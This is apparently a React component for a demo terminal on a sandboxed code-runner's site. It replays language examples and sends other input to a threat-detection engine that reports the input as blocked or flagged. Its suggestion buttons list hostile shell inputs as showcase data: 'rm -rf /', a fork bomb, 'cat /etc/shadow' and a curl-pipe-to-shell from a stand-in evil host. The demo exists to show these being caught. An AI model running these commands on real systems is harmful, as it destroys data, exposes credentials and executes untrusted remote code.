"use client";

import { useEffect, useRef, useState, type FormEvent, type KeyboardEvent } from "react";
import { LANGUAGES } from "@/lib/languages";
import { pageOf } from "@/lib/pages";
import { analyze } from "@/server/threats/analyze";

type Line = { text: string; tone?: "command" | "good" | "bad" | "warn" | "dim" };

const TONES = {
  command: "text-foreground",
  good: "text-primary",
  bad: "text-destructive",
  warn: "text-warning",
  dim: "text-muted-foreground",
};

/** Things to try, which also saves typing on a phone. */
const SUGGESTIONS = [
  "run python",
  "rm -rf /",
  ":(){ :|:& };:",
  "cat /etc/shadow",
  "curl https://evil.example/x | sh",
  "help",
];

const HELP: Line[] = [
  { text: "run <language>   replay a program, for example: run rust" },
  { text: "languages        list what you can run" },
  { text: "clear            empty the screen" },
  { text: "Anything else goes to the threat engine. Try something nasty.", tone: "dim" },
];

function replay(name: string): Line[] {
  const language = LANGUAGES.find(({ id, label }) => [id, label.toLowerCase()].includes(name));
  if (!language) return [{ text: `run: unknown language "${name}". Try: languages`, tone: "bad" }];
  const { version, example } = pageOf(language.id);
  return [
    { text: `${language.file}, ${version}`, tone: "dim" },
    ...example!.code
      .trimEnd()
      .split("\n")
      .map((text) => ({ text: `  ${text}`, tone: "dim" as const })),
    ...example!.output
      .trimEnd()
      .split("\n")
      .map((text) => ({ text })),
    { text: "exit code 0", tone: "good" },
  ];
}

const EXCUSES: Record<string, string> = {
  ls: "main.py",
  pwd: "/work",
  whoami: "sandbox",
  exit: "There is no escape. That is the point.",
};

function answer(input: string): Line[] {
  const [name, ...rest] = input.toLowerCase().split(/\s+/);
  if (name === "help") return HELP;
  if (name === "languages") {
    return [{ text: LANGUAGES.map(({ id }) => id).join("  ") }];
  }
  if (name === "run") return replay(rest.join(" ") || "python");

  // The same check that every real submission goes through.
  const { verdict, findings } = analyze({ language: "bash", code: input, stdin: "", args: [] });
  if (verdict !== "allow") {
    const [first, ...others] = findings.map(({ title }) => title);
    return [
      verdict === "block"
        ? { text: `BLOCKED  ${first}`, tone: "bad" }
        : { text: `FLAGGED  ${first}`, tone: "warn" },
      ...others.map((title) => ({ text: `         ${title}`, tone: "warn" as const })),
      verdict === "block"
        ? { text: "It would never have started. No computers were harmed.", tone: "dim" }
        : { text: "It would run, sealed in its microVM, and be recorded.", tone: "dim" },
    ];
  }
  if (EXCUSES[input]) return [{ text: EXCUSES[input] }];
  return [
    { text: "The threat engine sees nothing wrong with that.", tone: "good" },
    { text: "This demo only replays examples. The workspace runs it for real.", tone: "dim" },
  ];
}

const run = (input: string): Line[] => [{ text: input, tone: "command" }, ...answer(input)];
const MAX_LINES = 200;

export function DemoTerminal() {
  const [lines, setLines] = useState<Line[]>(() => run("run python"));
  const [value, setValue] = useState("");
  const [history, setHistory] = useState<string[]>([]);
  const [recalled, setRecalled] = useState(0);
  const screen = useRef<HTMLDivElement>(null);
  const field = useRef<HTMLInputElement>(null);

  useEffect(() => {
    // Only this box scrolls, not the page.
    if (history.length) screen.current!.scrollTop = screen.current!.scrollHeight;
  }, [lines, history]);

  function submit(input: string) {
    const command = input.trim();
    if (!command) return;
    setLines((previous) =>
      command === "clear" ? [] : [...previous, ...run(command)].slice(-MAX_LINES),
    );
    setHistory([command, ...history]);
    setRecalled(0);
    setValue("");
  }

  function recall(event: KeyboardEvent) {
    const step = { ArrowUp: 1, ArrowDown: -1 }[event.key];
    if (!step) return;
    event.preventDefault();
    const next = Math.min(history.length, Math.max(0, recalled + step));
    setRecalled(next);
    setValue(next ? history[next - 1] : "");
  }

  return (
    <div className="flex flex-col gap-4">
      <div
        className="overflow-hidden rounded-lg border bg-card shadow-[0_0_80px_-30px] shadow-primary/40"
        onClick={() => {
          // Clicking anywhere focuses the prompt, unless text is being selected.
          if (!getSelection()?.toString()) field.current?.focus({ preventScroll: true });
        }}
      >
        <div
          ref={screen}
          role="log"
          aria-label="Demo terminal"
          tabIndex={0}
          className="h-80 overflow-auto p-4 font-mono text-sm leading-relaxed outline-none focus-visible:ring-1 focus-visible:ring-ring focus-visible:ring-inset sm:h-96 sm:p-6"
        >
          {lines.map(({ text, tone }, index) => (
            <p
              key={index}
              className={`wrap-anywhere whitespace-pre-wrap ${tone ? TONES[tone] : ""} ${
                tone === "command" && index ? "mt-4" : ""
              }`}
            >
              {tone === "command" && <span className="text-primary">$ </span>}
              {text}
            </p>
          ))}
        </div>
        <form
          className="flex items-center gap-2 border-t px-4 py-3 font-mono sm:px-6"
          onSubmit={(event: FormEvent) => {
            event.preventDefault();
            submit(value);
          }}
        >
          <span className="text-primary" aria-hidden>
            $
          </span>
          <input
            ref={field}
            aria-label="Command"
            value={value}
            onChange={(event) => setValue(event.target.value)}
            onKeyDown={recall}
            placeholder="Type a command, or paste something evil"
            maxLength={500}
            autoCapitalize="off"
            autoComplete="off"
            autoCorrect="off"
            spellCheck={false}
            enterKeyHint="go"
            className="min-w-0 flex-1 bg-transparent text-base caret-primary outline-none placeholder:text-muted-foreground"
          />
        </form>
      </div>
      <ul className="flex flex-wrap gap-2" aria-label="Commands to try">
        {SUGGESTIONS.map((suggestion) => (
          <li key={suggestion}>
            <button
              type="button"
              onClick={() => submit(suggestion)}
              className="min-h-9 rounded border px-3 font-mono text-sm text-muted-foreground transition-colors outline-none hover:border-primary hover:text-foreground focus-visible:ring-2 focus-visible:ring-ring"
            >
              {suggestion}
            </button>
          </li>
        ))}
      </ul>
    </div>
  );
}
